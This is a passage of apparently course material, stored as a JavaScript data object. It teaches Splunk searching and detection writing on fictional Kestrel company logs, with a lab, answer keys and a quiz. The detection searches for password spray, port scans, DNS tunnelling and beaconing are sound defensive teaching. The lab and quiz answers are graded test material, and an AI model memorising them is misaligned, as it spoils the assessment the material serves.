<p>Under the search bar you can pick <strong>Fast</strong> (only the fields your search needs), <strong>Smart</strong> (the default: discovers fields for plain event searches, behaves like Fast for reports), or <strong>Verbose</strong> (discovers every field, slowest). The sidebar on the left lists <strong>selected fields</strong> (always shown, by default host, source and sourcetype) and <strong>interesting fields</strong> (fields that appear in at least 20 percent of the events returned). Clicking a field shows its top values with counts. That one click answers many Tier 1 questions, but it only covers the events returned, and for high-cardinality fields it shows only the top values. When the answer matters, write it as a search.</p>

<h4>The pipeline</h4>
<p>After the base search, the pipe character <code>|</code> sends results into a command, and each command's output feeds the next. Read a search left to right like a recipe.</p>
<pre>index=kestrel sourcetype=kestrel:winauth EventCode=4625
| stats count by TargetUserName
| sort - count
| head 5</pre>
<p>This means: find failed logons, count them per account, sort with the biggest count first, keep the top five. The commands you will use every day:</p>
<table>
<tr><th>Command</th><th>What it does</th><th>Example</th></tr>
<tr><td><code>stats</code></td><td>Aggregates: count, distinct count, sum, values. Returns a table, not events.</td><td><code>| stats count by clientip</code></td></tr>
<tr><td><code>top</code> / <code>rare</code></td><td>Most or least common values of a field, with count and percent. Default limit 10.</td><td><code>| top limit=5 useragent</code></td></tr>
<tr><td><code>table</code></td><td>Shows only the listed fields, in that order, as columns.</td><td><code>| table _time, TargetUserName, IpAddress</code></td></tr>
<tr><td><code>fields</code></td><td>Keeps (or with <code>-</code>, removes) fields. Speeds up searches.</td><td><code>| fields - _raw</code></td></tr>
<tr><td><code>sort</code></td><td>Orders results. <code>-</code> means descending. Default limit is 10,000 rows; <code>sort 0</code> removes the limit.</td><td><code>| sort - count</code></td></tr>
<tr><td><code>head</code> / <code>tail</code></td><td>First or last N results.</td><td><code>| head 20</code></td></tr>
<tr><td><code>dedup</code></td><td>Keeps the first event for each value (or combination) of the fields. Events come back newest first, so the first is the most recent.</td><td><code>| dedup TargetUserName</code></td></tr>
<tr><td><code>rename</code></td><td>Changes a field name for display.</td><td><code>| rename IpAddress AS src</code></td></tr>
</table>
<p>The most important habit: <strong>filter in the base search, then transform</strong>. <code>index=kestrel sourcetype=kestrel:winauth EventCode=4625 | stats count</code> is far faster than <code>index=kestrel | search EventCode=4625 | stats count</code>, because the first form lets the indexers skip everything else.</p>

<h4>Reading Windows authentication events in Splunk</h4>
<p>Today's Windows data is a flattened export from the Kestrel domain controllers and servers. Column names match the fields in the event XML, which is also how the Splunk Add-on for Windows names them when it collects events in XML format.</p>
<table>
<tr><th>EventCode</th><th>Meaning</th><th>Fields to read</th></tr>
<tr><td>4624</td><td>An account successfully logged on.</td><td>TargetUserName, IpAddress, LogonType, WorkstationName</td></tr>
<tr><td>4625</td><td>An account failed to log on.</td><td>TargetUserName, IpAddress, Status, SubStatus</td></tr>
<tr><td>4634</td><td>An account was logged off.</td><td>TargetUserName, LogonType</td></tr>
<tr><td>4672</td><td>Special privileges assigned to a new logon (an admin-equivalent logon).</td><td>SubjectUserName</td></tr>
<tr><td>4740</td><td>A user account was locked out. Logged on the domain controller.</td><td>TargetUserName (the locked account), TargetDomainName (the <strong>caller computer</strong>, the machine whose bad attempts caused the lockout)</td></tr>
</table>
<p>The 4740 detail trips up new analysts: in that event the field called TargetDomainName does not hold a domain at all. The Windows event viewer labels the same value "Caller Computer Name." It is how you find the laptop with the stale saved password.</p>
<p>Logon types you will see: <strong>2</strong> interactive (at the keyboard), <strong>3</strong> network (file shares, most domain authentication), <strong>5</strong> service, <strong>10</strong> remote interactive (RDP). A 4625 carries two failure codes: <code>Status</code> is the overall result and <code>SubStatus</code> is the detail. Codes worth memorizing: SubStatus <code>0xC000006A</code> wrong password for a real account and <code>0xC0000064</code> the account name does not exist (both with Status <code>0xC000006D</code>, a generic logon failure); SubStatus <code>0xC0000072</code> the account is disabled; and Status <code>0xC0000234</code> the account is locked out, which comes with SubStatus <code>0x0</code>. So a lockout shows up in Status, not SubStatus: search both fields.</p>

<h4>Reading web access logs</h4>
<p>KST-WEB-01 runs nginx, which writes one line per request in the combined log format. Every part of the line becomes a field under <code>access_combined</code>:</p>
<pre class="data">198.51.100.122 - - [25/Jan/2027:14:02:11 +0000] "GET /products/ HTTP/1.1" 200 18230 "https://www.kestrelmfg.example/" "Mozilla/5.0 (...)"
clientip        ident user  timestamp (UTC)     method uri  version    status bytes  referer                           useragent</pre>
<p>The status code is the server's answer, and it is the fastest way to see what a client was doing:</p>
<table>
<tr><th>Status</th><th>Meaning</th><th>What a burst of it can mean</th></tr>
<tr><td>200</td><td>OK, content returned</td><td>Normal browsing, or a login page re-displayed after a wrong password</td></tr>
<tr><td>301 / 302</td><td>Redirect</td><td>A 302 after a POST to a login page often means the login succeeded</td></tr>
<tr><td>401 / 403</td><td>Authentication required / forbidden</td><td>Someone probing protected folders such as /.git/ or /admin/</td></tr>
<tr><td>404</td><td>Not found</td><td>Content discovery: a tool guessing file and folder names from a word list</td></tr>
<tr><td>500</td><td>Server error</td><td>Malformed input reaching the application, sometimes injection attempts</td></tr>
</table>
<p>Three questions you can answer in under a minute with <code>stats</code>: who is generating errors (<code>status&gt;=400 | stats count by clientip</code>), what they are using (<code>stats count by useragent</code>), and what they found (<code>status=200 clientip=X | stats count by uri_path</code>). The <code>bytes</code> field is also useful: when the same page suddenly returns a very different size, the content changed. Keep that in mind for Thursday.</p>
<p>Note that nginx records only the request line, not the request body. A POST to a login page shows the URL and the response, never the username or password typed. To learn which account was targeted you need a second source, such as the application's own audit log or the authentication server's events. Correlating two sources on time and IP is a skill you will use every day.</p>

<h4>Worked example: who is failing to log on?</h4>
<p>Suppose a help desk ticket says "several users could not reach the file share this morning." A first search:</p>
<pre>index=kestrel sourcetype=kestrel:winauth EventCode=4625
| stats count by TargetUserName, IpAddress, SubStatus
| sort - count</pre>
<p>Typical output from a quiet day looks like this:</p>
<pre class="data">TargetUserName  IpAddress      SubStatus    count
bcarter         10.10.20.20    0xC000006A   2
hkim            10.10.30.60    0xC000006A   1
wcole           10.10.40.20    0xC000006A   1</pre>
<p>One or two bad passwords per user from that user's own workstation is normal human typing. What would not be normal: one IpAddress next to dozens of different accounts (a password spray, Tuesday's topic), or one account failing hundreds of times (a brute force), or a run of failures followed by a 4740 lockout. Swap the order of the <code>by</code> fields and the same search answers a different question. That is the core skill this week: one dataset, many questions, each a small change to the search.</p>

<div class="callout"><strong>Exam tip:</strong> CySA+ questions often show a short SIEM query or a table of results and ask what it detects or what the analyst should do next. Practise reading a search out loud: base search (which data, which time), then each command in order. If a query filters on the wrong field, or uses a free-text term that could match a port number, that is often the point of the question.</div>
<div class="callout"><strong>Analyst tip:</strong> Every search you paste into a ticket should start with <code>index=</code>, <code>sourcetype=</code> and an explicit time range. The next analyst can rerun it exactly, and it will not quietly search every index on the server.</div>
` },
      lab: {
        title: 'First searches on a day of Kestrel logs',
        intro: `<p>It is Tuesday morning, 2027-01-26. Dana Whitfield wants a quick read of yesterday, Monday 2027-01-25, before the 09:00 stand-up. Five Kestrel log sources for that day are indexed in Kestrel Search. All timestamps are UTC. Answer each task with a search in <strong>Kestrel Search</strong>, Kestrel's SIEM search page in this site. It runs SPL and behaves like Splunk's Search &amp; Reporting app: a search bar, a time range picker, a timeline, a fields sidebar, and Events, Statistics and Visualization tabs. When a search answers a task, click <strong>Save As > Report</strong> and give it a title in the Kestrel format, for example <code>KST - Auth - Failed logons per day</code>. Reports stay with your progress and are listed under Reports in the app bar; you will reuse them on Wednesday and in Thursday's portfolio.</p>
<p><strong>Setup (about 10 minutes).</strong> Click <strong>Open in Kestrel Search</strong> below. The five sources are in <code>index=kestrel</code> with the sourcetypes listed under Lab data (the web log as <code>access_combined</code> with host <code>KST-WEB-01</code>), and the time picker is set to Monday 2027-01-25, 00:00 to 24:00 UTC. Keep it there: Wednesday's and Thursday's logs share the same index, and All time would mix the days. Run <code>index=kestrel | stats count by sourcetype</code>, then open each sourcetype and look at a few events and the fields sidebar before you start the tasks.</p>`,
        steps: [
          { text: 'Open Kestrel Search from this lab, run index=kestrel | stats count by sourcetype for Monday 2027-01-25, and open each sourcetype with "index=kestrel sourcetype=<name>" to read a few events and its fields.', min: 10 },
          { text: 'Task 1: write a search on kestrel:winauth that counts every EventCode=4625 event for the day.', min: 6 },
          { text: 'Task 2: rerun the 4625 count limited to 08:00:00 up to (not including) 10:00:00 UTC, once with the time picker (Advanced: Earliest 2027-01-25 08:00:00, Latest 2027-01-25 10:00:00, Apply) and once with earliest/latest in the search. Both should match. Then click Open in Kestrel Search on this lab again to put the picker back on all of Monday.', min: 6 },
          { text: 'Tasks 3 and 4: search for EventCode=4740 and table _time, TargetUserName and TargetDomainName to find the locked account and its caller computer.', min: 6 },
          { text: 'Task 5: on access_combined, count status=404 responses by clientip and sort descending.', min: 7 },
          { text: 'Task 6: for the top 404 client, use stats count by useragent (or the field sidebar) to identify the tool.', min: 6 },
          { text: 'Task 7: on kestrel:dns, count events by reply_code and read the NXDOMAIN row.', min: 6 },
          { text: 'Task 8: on kestrel:proxy, find events where action=blocked and category=phishing, and table _time, user, src_ip, url.', min: 6 },
          { text: 'Check that each of your eight searches is saved with Save As > Report, with a title in the KST - Category - What format that says what question it answers.', min: 3 }
        ],
        search: { datasets: ['w03-kestrel-winauth-2027-01-25', 'w03-kestrel-web-2027-01-25', 'w03-kestrel-fw-2027-01-25', 'w03-kestrel-dns-2027-01-25', 'w03-kestrel-proxy-2027-01-25'], query: 'index=kestrel | stats count by sourcetype', earliest: '01/25/2027:00:00:00', latest: '01/26/2027:00:00:00' },
        files: [
          { name: 'kestrel-winauth-2027-01-25.csv', path: 'data/labs/w03/kestrel-winauth-2027-01-25.csv', note: 'Windows Security events from DCs and servers (670 rows). Sourcetype kestrel:winauth.' },
          { name: 'kestrel-web-2027-01-25.log', path: 'data/labs/w03/kestrel-web-2027-01-25.log', note: 'nginx access log from KST-WEB-01 (1,441 lines). Sourcetype access_combined.' },
          { name: 'kestrel-fw-2027-01-25.csv', path: 'data/labs/w03/kestrel-fw-2027-01-25.csv', note: 'Perimeter firewall traffic log (2,206 rows). Sourcetype kestrel:fw.' },
          { name: 'kestrel-dns-2027-01-25.csv', path: 'data/labs/w03/kestrel-dns-2027-01-25.csv', note: 'DNS query log from KST-DC-01/02 (2,308 rows). Sourcetype kestrel:dns.' },
          { name: 'kestrel-proxy-2027-01-25.csv', path: 'data/labs/w03/kestrel-proxy-2027-01-25.csv', note: 'Web proxy / URL filtering log (1,280 rows). Sourcetype kestrel:proxy.' }
        ],
        data: `<p><strong>What the files look like</strong> (header and a sample line):</p>
<pre class="data">kestrel-winauth-2027-01-25.csv
timestamp,EventCode,ComputerName,SubjectUserName,TargetUserName,TargetDomainName,IpAddress,LogonType,Status,SubStatus,WorkstationName
2027-01-25T00:00:07Z,4624,KST-FS-01,,svc_backup,KESTREL,10.20.6.10,3,,,KST-BKP-01
2027-01-25T00:00:07Z,4672,KST-FS-01,svc_backup,,,,,,,

kestrel-web-2027-01-25.log
198.51.100.122 - - [25/Jan/2027:01:35:29 +0000] "GET /assets/css/site.css HTTP/1.1" 200 31220 "-" "Mozilla/5.0 (compatible; ExampleBot/2.1; +https://bot.example/help)"

kestrel-fw-2027-01-25.csv
timestamp,src_ip,src_port,dest_ip,dest_port,transport,app,action,bytes_out,bytes_in,rule,src_zone,dest_zone

kestrel-dns-2027-01-25.csv
timestamp,src_ip,query,record_type,reply_code,answer
2027-01-25T00:07:13Z,10.10.40.22,kst-bkp-01.corp.kestrelmfg.example,A,NOERROR,10.20.6.10

kestrel-proxy-2027-01-25.csv
timestamp,src_ip,user,http_method,url,dest_host,status,bytes_out,bytes_in,category,action,http_user_agent</pre>
<p><strong>Expected output shape.</strong> Your results will have these columns; the values below are placeholders, not answers.</p>
<pre class="data">Task 1:   count
          nn

Task 3-4: _time                 TargetUserName   TargetDomainName
          2027-01-25 hh:mm:ss   (account)        (computer)

Task 5:   clientip        count
          (ip)            nnn
          (ip)            n</pre>`,
        tasks: [
          { q: 'How many EventCode 4625 (failed logon) events are in the Windows auth data for 2027-01-25?', accept: ['92'], hint: 'index=kestrel sourcetype=kestrel:winauth EventCode=4625 | stats count, with the time picker on Monday 2027-01-25 (All time would also count Wednesday\'s events).', explain: 'index=kestrel sourcetype=kestrel:winauth EventCode=4625 | stats count returns 92. Most of them come from a single source early in the day, which is Tuesday\'s investigation.' },
          { q: 'How many 4625 events fall between 08:00:00 and 09:59:59 UTC?', accept: ['77'], hint: 'Add earliest="01/25/2027:08:00:00" latest="01/25/2027:10:00:00" to the search. Kestrel Search reads and shows times in UTC.', explain: '77 of the day\'s 92 failures happen in that two-hour window (02:00 to 04:00 Kansas City time), when almost nobody is working. A burst of failures at night is worth a second look.' },
          { q: 'Which account was locked out (EventCode 4740)?', accept: ['tnguyen', 'kestrel\\tnguyen', 'corp\\tnguyen', 'tnguyen@corp.kestrelmfg.example'], hint: 'index=kestrel sourcetype=kestrel:winauth EventCode=4740 | table _time, TargetUserName, TargetDomainName', explain: 'One 4740 event at 15:34:14 UTC on KST-DC-01 locks out tnguyen, after five 4625 failures with SubStatus 0xC000006A from 10.10.20.134.' },
          { q: 'What is the caller computer name in that lockout event?', accept: ['KST-LT-0234', 'kst-lt-0234.corp.kestrelmfg.example'], hint: 'In 4740, the caller computer is stored in TargetDomainName.', explain: 'TargetDomainName in a 4740 holds the caller computer: KST-LT-0234, tnguyen\'s own laptop. A user\'s own device repeatedly sending an old password (a mapped drive or phone mail profile) is the usual benign cause; the help desk fix is to clear the saved credential.' },
          { q: 'Which client IP received the most 404 responses from KST-WEB-01?', accept: ['192.0.2.66'], hint: 'index=kestrel sourcetype=access_combined status=404 | stats count by clientip | sort - count', explain: '192.0.2.66 received 293 of the day\'s 301 404s. No other client has more than one. A single client generating hundreds of 404s is content discovery: guessing paths to find hidden pages.' },
          { q: 'What tool name appears in that client\'s user agent?', accept: ['gobuster', 'gobuster/3.6', 'gobuster 3.6'], hint: 'index=kestrel sourcetype=access_combined clientip=<the client from task 5> | stats count by useragent', explain: 'Every request from 192.0.2.66 carries the user agent gobuster/3.6, an open-source directory and file brute-forcing tool. User agents are easy to fake, so treat this as a strong hint rather than proof, but here the request pattern (word list, .php and .bak variants, seconds apart) matches.' },
          { q: 'How many DNS queries returned NXDOMAIN?', accept: ['65'], hint: 'index=kestrel sourcetype=kestrel:dns | stats count by reply_code', explain: 'stats count by reply_code shows 65 NXDOMAIN. They are typos and stale names (wpad, kst-fs1, misspelled vendor sites), spread across many clients. A single host with hundreds of NXDOMAINs to random-looking names would suggest a domain generation algorithm instead.' },
          { q: 'Which user\'s web request was blocked by the proxy in the phishing category?', accept: ['dlang', 'kestrel\\dlang'], hint: 'index=kestrel sourcetype=kestrel:proxy action=blocked category=phishing | table _time, user, src_ip, url', explain: 'dlang (Dale Lang, Finance, KST-FIN-WS-014, 10.10.20.15) requested https://secure-invoice-review.example/login?inv=88412 at 16:22:01 UTC and the proxy blocked it. The block worked, but someone sent dlang a link: the email is the next thing to find.' }
        ]
      },
      check: { questions: [
        { q: 'A new analyst runs a search over All time with no index specified, and it takes ten minutes. Which change will speed it up the MOST?', options: ['Switch the search mode from Smart to Verbose so every field is discovered', 'Add | sort - count at the end', 'Add index= and sourcetype= and narrow the time range', 'Add | fields _raw at the end so less data is sent to the browser'], answer: 2, explain: 'Index, sourcetype and time are applied by the indexers before anything else, so they cut the data read from disk. Verbose mode is slower, and commands added at the end run after all the expensive work is done.' },
        { q: 'Which Splunk component would a SOC deploy on each domain controller to send the Windows Security log to the indexers with the least overhead?', options: ['Universal forwarder', 'Heavy forwarder', 'Search head', 'HTTP Event Collector'], answer: 0, explain: 'The universal forwarder is the lightweight agent that only collects and ships data. A heavy forwarder is a full Splunk instance used when data must be parsed or filtered before indexing.' },
        { q: 'An analyst needs only firewall events, but the same firewall also sends system health messages to Splunk. Which field BEST separates the two?', options: ['host', 'splunk_server', 'source', 'sourcetype'], answer: 3, explain: 'Both message types come from the same host and usually arrive on the same syslog input (the same source), but they are different formats and are assigned different sourcetypes. sourcetype is how you select a kind of data; splunk_server only names the indexer that stored the event.' },
        { q: 'A ticket says a user was locked out at 9:10 a.m. Kansas City time. The analyst\'s Splunk preferences are set to UTC. Which time should they search around?', options: ['03:10', '15:10', '09:10', '21:10'], answer: 1, explain: 'In winter Kansas City is UTC-6, so 09:10 Central is 15:10 UTC. Mixing time zones is one of the most common reasons an analyst "cannot find" an event.' },
        { q: 'What is the difference between NOT action=allowed and action!=allowed?', options: ['There is no difference', 'NOT is case sensitive and != is not', '!= also returns events that have no action field; NOT does not', 'NOT also returns events that have no action field; != does not'], answer: 3, explain: 'action!=allowed only matches events where the field exists with another value. NOT action=allowed also returns events that lack the field entirely, which can bring in unrelated data.' },
        { q: 'A lockout event 4740 shows TargetUserName=mtorres and TargetDomainName=KST-LT-0388. What does KST-LT-0388 represent?', options: ['The NetBIOS domain that the mtorres account belongs to', 'The domain controller that processed and recorded the lockout', 'The caller computer that sent the failed attempts', 'The computer where mtorres last logged on successfully'], answer: 2, explain: 'In 4740 the TargetDomainName field holds the Caller Computer Name. It points to the device sending bad credentials, often a laptop or phone with an old saved password, or the source of an attack.' },
        { q: 'Which SubStatus on a 4625 event indicates that the account name does not exist?', options: ['0xC0000064', '0xC000006A', '0xC0000234', '0xC0000072'], answer: 0, explain: '0xC0000064 means no such user. Many 0xC0000064 failures from one source suggest an attacker guessing usernames. 0xC000006A is a wrong password for a real account and 0xC0000072 a disabled account. 0xC0000234 (locked out) is a Status code; a lockout failure carries SubStatus 0x0.' },
        { q: 'Which search returns the ten source IPs with the most blocked connections, largest first?', options: ['index=fw | top limit=10 src_ip action=blocked', 'index=fw action=blocked | top limit=10 src_ip', 'index=fw action=blocked | sort src_ip | head 10', 'index=fw action=blocked | dedup src_ip | head 10'], answer: 1, explain: 'Filter to blocked events first, then top counts values and sorts by count descending. top is not a filter, so action=blocked written after it does not limit the events to blocked ones; sort src_ip | head 10 sorts by address rather than by count, and dedup throws away the counts.' },
        { q: 'An analyst adds a new field extraction for an old sourcetype today. Can they use the new field on events indexed last month?', options: ['No, fields are fixed on disk when the data is indexed', 'Only after the old events are re-indexed with the new extraction', 'Yes, most extractions are applied at search time', 'Only for CSV data, because its columns are indexed fields'], answer: 2, explain: 'Splunk applies most extractions at search time, so a new extraction works on all existing data. Index-time fields, such as indexed CSV columns, are the exception.' },
        { q: 'Which search returns the most recent logon event for each user, one row per user?', options: ['... EventCode=4624 | stats count by TargetUserName | table TargetUserName, count', '... EventCode=4624 | top limit=100 TargetUserName', '... EventCode=4624 | sort TargetUserName | head 1 | table _time, TargetUserName', '... EventCode=4624 | dedup TargetUserName | table _time, TargetUserName'], answer: 3, explain: 'Splunk returns events newest first, so dedup TargetUserName keeps the most recent logon per account and table shows its time. stats count and top give counts without the latest event\'s details, and sort TargetUserName | head 1 returns a single row for whichever account sorts first.' }
      ] },
      submit: {
        prompt: 'Write a one-page "Splunk at Kestrel: first five minutes" note for an analyst starting next week. Explain index, sourcetype, host and source using today\'s data as examples, explain the UTC versus Central time trap with a worked conversion, and include three of today\'s searches. For each search, give the SPL, say what question it answers, and explain what each part of the pipeline does.',
        minWords: 250,
        rubric: ['Defines index, sourcetype, host and source correctly with Kestrel examples', 'Explains the time zone issue with a correct UTC/Central conversion', 'Three working searches that start with index, sourcetype and a time scope', 'Each search is explained command by command in plain language']
      }
    },
    {
      n: 2,
      title: 'Statistics and detection searches',
      summary: 'stats, timechart, eval, where, rex and lookups; write 8 detection searches with thresholds.',
      learn: { html: `
<p>Monday's searches answered "what happened?" Today's answer "what is unusual?" That is the difference between looking things up and detecting. Almost every detection in a SIEM is the same shape: <strong>select the right events, aggregate them, compare the result to a threshold</strong>. The commands that do this are <code>stats</code>, <code>eval</code>, <code>where</code>, <code>rex</code>, <code>timechart</code> and <code>lookup</code>.</p>

<h4>stats: the workhorse</h4>
<p><code>stats</code> turns many events into a small table. You choose one or more functions and, optionally, the fields to group by.</p>
<table>
<tr><th>Function</th><th>Returns</th><th>Detection use</th></tr>
<tr><td><code>count</code></td><td>Number of events</td><td>Failures per account, requests per IP</td></tr>
<tr><td><code>dc(field)</code></td><td>Distinct count: how many different values</td><td>Accounts tried per source (spray), ports per source (scan)</td></tr>
<tr><td><code>sum(field)</code>, <code>avg(field)</code></td><td>Total, mean</td><td>Bytes sent per host (exfiltration)</td></tr>
<tr><td><code>min</code>, <code>max</code>, <code>range</code></td><td>Smallest, largest, max minus min</td><td><code>range(_time)</code> is how long an activity lasted, in seconds</td></tr>
<tr><td><code>values(field)</code>, <code>list(field)</code></td><td>Distinct values / all values, as a multivalue field</td><td>Which accounts did this IP try?</td></tr>
<tr><td><code>earliest(field)</code>, <code>latest(field)</code></td><td>Value from the oldest / newest event</td><td>First and last time a host was seen</td></tr>
<tr><td><code>stdev(field)</code></td><td>Standard deviation</td><td>Low spread in time gaps means machine-regular traffic</td></tr>
</table>
<p>You can combine functions and rename results with <code>AS</code>:</p>
<pre>index=kestrel sourcetype=kestrel:winauth EventCode=4625
| stats count AS fails, dc(TargetUserName) AS accounts, values(SubStatus) AS reasons,
        min(_time) AS first, max(_time) AS last BY IpAddress
| eval first=strftime(first, "%H:%M:%S"), last=strftime(last, "%H:%M:%S")
| sort - accounts</pre>
<p>A useful trick is a conditional count inside <code>stats</code>: <code>count(eval(EventCode=4624)) AS successes</code> counts only the events where the expression is true. That lets one search count failures and successes side by side.</p>
<p>Two relatives of <code>stats</code> keep the events instead of collapsing them. <code>eventstats</code> computes the same aggregates and adds the result to every event, so you can compare each event with its group's average. <code>streamstats</code> computes running values in the order events arrive, such as "the previous event's time for this host," which is how you measure the gap between connections.</p>

<h4>timechart and bin: counts over time</h4>
<p><code>timechart</code> is <code>stats</code> with time on the x axis. It buckets <code>_time</code> into spans and counts (or sums, or averages) per bucket, optionally split by a field.</p>
<pre>index=kestrel sourcetype=kestrel:fw action=blocked
| timechart span=1h count BY dest_port limit=5</pre>
<p>By default <code>timechart</code> shows the 10 largest series and groups the rest into OTHER; <code>limit=</code> changes that. On the Visualization tab, a spike jumps out in a way that a table of 24 rows never will. When you need the same buckets but want to keep using <code>stats</code> (for example, to count per bucket <em>and</em> per IP), use <code>bin</code>:</p>
<pre>index=kestrel sourcetype=kestrel:winauth EventCode=4625
| bin _time span=10m
| stats count BY _time, IpAddress
| where count &gt;= 10</pre>
<p>This is a classic brute-force or spray detection: ten or more failures from one source inside a ten-minute window.</p>

<h4>eval: compute new fields</h4>
<p><code>eval</code> creates or overwrites a field using an expression. It is how you convert units, classify events, and build the values you later threshold on.</p>
<table>
<tr><th>Expression</th><th>Result</th></tr>
<tr><td><code>eval mb=round(bytes_out/1024/1024, 2)</code></td><td>Bytes to megabytes, two decimals</td></tr>
<tr><td><code>eval qlen=len(query)</code></td><td>Length of a DNS name in characters</td></tr>
<tr><td><code>eval user=lower(TargetUserName)</code></td><td>Normalize case before grouping</td></tr>
<tr><td><code>eval kind=if(LogonType=10, "rdp", "other")</code></td><td>Two-way classification</td></tr>
<tr><td><code>eval sev=case(count&gt;100, "high", count&gt;20, "medium", true(), "low")</code></td><td>Multi-way classification; <code>true()</code> is the default branch</td></tr>
<tr><td><code>eval hour=strftime(_time, "%H")</code></td><td>Hour of day as text, for after-hours rules</td></tr>
<tr><td><code>eval src=coalesce(IpAddress, src_ip)</code></td><td>First non-null value, to line up field names from two sourcetypes</td></tr>
<tr><td><code>eval cmd=urldecode(uri)</code></td><td>Decodes %20, %2F and friends in a URL</td></tr>
</table>
<p>In <code>eval</code>, text values go in double quotes and field names do not. <code>eval x=status</code> copies the field; <code>eval x="status"</code> sets the literal word.</p>

<h4>where versus search</h4>
<p>After a pipe you can filter with either <code>search</code> or <code>where</code>. They look alike and behave differently.</p>
<table>
<tr><th></th><th><code>| search</code></th><th><code>| where</code></th></tr>
<tr><td>Syntax</td><td>Same as the base search: <code>field=value</code>, wildcards with *</td><td>An eval expression: <code>count&gt;=10</code>, <code>like(uri, "%.php")</code></td></tr>
<tr><td>Case</td><td>Values are case insensitive</td><td>String comparisons are case sensitive</td></tr>
<tr><td>Compare two fields</td><td>No</td><td>Yes: <code>where bytes_out &gt; bytes_in</code></td></tr>
<tr><td>Typical use</td><td>Filtering on a value</td><td>Thresholds and computed conditions after stats or eval</td></tr>
</table>
<p>A good rule: put plain value filters in the base search, and use <code>where</code> for thresholds after you have aggregated.</p>

<h4>rex: extract a field with a regular expression</h4>
<p>When the field you need is buried inside another field or inside <code>_raw</code>, <code>rex</code> pulls it out with a named capture group, written <code>(?&lt;name&gt;pattern)</code>.</p>
<pre>index=kestrel sourcetype=kestrel:dns
| rex field=query "(?&lt;domain&gt;[^.]+\\.[^.]+)$"
| stats dc(query) AS unique_names BY domain
| sort - unique_names</pre>
<p>Read the pattern from the right: <code>$</code> anchors at the end of the name, <code>[^.]+</code> is "one or more characters that are not a dot," and <code>\\.</code> is a literal dot. So the group captures the last two labels, such as <code>office-suite.example</code> from <code>teams.office-suite.example</code>. (This shortcut is wrong for names like <code>example.co.uk</code>, where the registered domain has three labels. For this week's data it is fine.) Counting distinct full names per registered domain is a strong DNS tunneling signal: normal domains have a handful of host names, while a tunnel invents a new random name for every chunk of data.</p>
<p>Other <code>rex</code> options worth knowing: <code>max_match=0</code> extracts every match into a multivalue field, and <code>mode=sed</code> rewrites text, for example masking card numbers before results are shared. Test patterns first in the Kestrel Regex Tester (Tools menu), which highlights matches and capture groups as you type. Splunk uses PCRE syntax and the tester uses the JavaScript flavor; for the patterns in this course they behave the same. Inside SPL, a backslash in a quoted pattern sometimes needs to be doubled, so if a pattern works in the tester and not in the search, check your escaping.</p>

<h4>Lookups: adding context</h4>
<p>A <strong>lookup</strong> joins your events to a table that lives outside the logs: an asset inventory, a list of admin accounts, a threat intelligence feed. In Splunk a lookup is a CSV <strong>lookup table file</strong> plus a <strong>lookup definition</strong> that gives it a name and its match options; an administrator or detection engineer usually maintains both. In Kestrel Search the week's lookups are already defined.</p>
<pre>| inputlookup kestrel_assets
| where criticality="critical"</pre>
<p><code>inputlookup</code> is a generating command: it starts the search (so it begins with a pipe) and returns the table's rows. <code>lookup</code> enriches events you already have:</p>
<pre>index=kestrel sourcetype=kestrel:winauth EventCode=4625
| stats count BY IpAddress
| lookup kestrel_assets ip AS IpAddress OUTPUT host, owner, dept, criticality</pre>
<p>The part after the lookup name says which lookup column matches which event field (<code>ip AS IpAddress</code>), and <code>OUTPUT</code> lists the columns to add. <code>OUTPUT</code> overwrites fields that already exist; <code>OUTPUTNEW</code> only fills fields that are empty. <code>outputlookup</code> writes search results to a lookup, which is how teams maintain watch lists from Splunk itself.</p>
<p>Threat intelligence matching is the same pattern:</p>
<pre>index=kestrel sourcetype=kestrel:dns
| lookup kestrel_ioc indicator AS query OUTPUT ioc_type, confidence, description
| where isnotnull(ioc_type)
| stats count, values(src_ip) AS clients BY query, confidence</pre>
<p>By default a CSV lookup is an <strong>exact match</strong>. If the IOC list contains <code>bad.test</code> and the client asked for <code>x1.bad.test</code>, nothing matches. Either list the full names, extract the registered domain with <code>rex</code> first and match on that, or configure a wildcard match type in the lookup definition's advanced options. Knowing why a lookup did not match is as important as knowing how to write one.</p>

<h4>Eight detection patterns</h4>
<table>
<tr><th>Detection</th><th>Core of the search</th><th>Threshold idea</th></tr>
<tr><td>Brute force on one account</td><td><code>EventCode=4625 | stats count BY TargetUserName, IpAddress</code></td><td>count &gt;= 20 in 10 minutes</td></tr>
<tr><td>Password spray</td><td><code>EventCode=4625 | stats dc(TargetUserName) AS accounts BY IpAddress</code></td><td>accounts &gt;= 10</td></tr>
<tr><td>Spray that worked</td><td><code>stats count(eval(EventCode=4625)) AS f, count(eval(EventCode=4624)) AS s BY IpAddress</code></td><td>f &gt;= 10 AND s &gt; 0</td></tr>
<tr><td>Web content discovery</td><td><code>status=404 | stats count BY clientip</code></td><td>count &gt;= 100</td></tr>
<tr><td>Port scan</td><td><code>action=blocked | stats dc(dest_port) BY src_ip</code></td><td>ports &gt;= 50</td></tr>
<tr><td>DNS tunneling</td><td><code>eval qlen=len(query) | where qlen&gt;50</code>, or distinct names per domain</td><td>any, from one host</td></tr>
<tr><td>Beaconing</td><td>Gaps between connections per host and destination</td><td>many connections, low stdev of the gap</td></tr>
<tr><td>Known bad indicator</td><td><code>lookup kestrel_ioc ... | where isnotnull(ioc_type)</code></td><td>any match</td></tr>
</table>
<p>Beaconing is the one that needs <code>streamstats</code>. Malware that phones home on a timer produces connections at a near-constant interval. Sort oldest first, take each event's previous time for the same host, and measure the gap:</p>
<pre>index=kestrel sourcetype=kestrel:proxy
| sort 0 _time
| streamstats current=f last(_time) AS prev BY src_ip, dest_host
| eval gap=_time-prev
| stats count, avg(gap) AS avg_gap, stdev(gap) AS sd_gap BY src_ip, dest_host
| where count&gt;=20 AND sd_gap&lt;30</pre>
<p><code>current=f</code> means "do not include the current event," so <code>last(_time)</code> is the time of the previous event for that pair. A person browsing a site has gaps from seconds to hours. A beacon has dozens of gaps all within a few seconds of each other.</p>

<h4>Worked example: from a question to a detection</h4>
<p>Here is how a senior analyst builds a detection, step by step, using a different day of data than your lab. The question from the SOC manager: "Would we notice if someone sprayed passwords against our domain controllers?"</p>
<p><strong>Step 1: look at the raw events.</strong> Start small and read what you have before you aggregate.</p>
<pre>index=kestrel sourcetype=kestrel:winauth EventCode=4625
| table _time, ComputerName, TargetUserName, IpAddress, SubStatus
| head 50</pre>
<p>You learn which fields are populated, what the source address looks like, and which SubStatus values appear.</p>
<p><strong>Step 2: aggregate on the behavior.</strong> A spray is "one source, many accounts," so the key measure is a distinct count of accounts per source.</p>
<pre>index=kestrel sourcetype=kestrel:winauth EventCode=4625
| stats count AS fails, dc(TargetUserName) AS accounts BY IpAddress
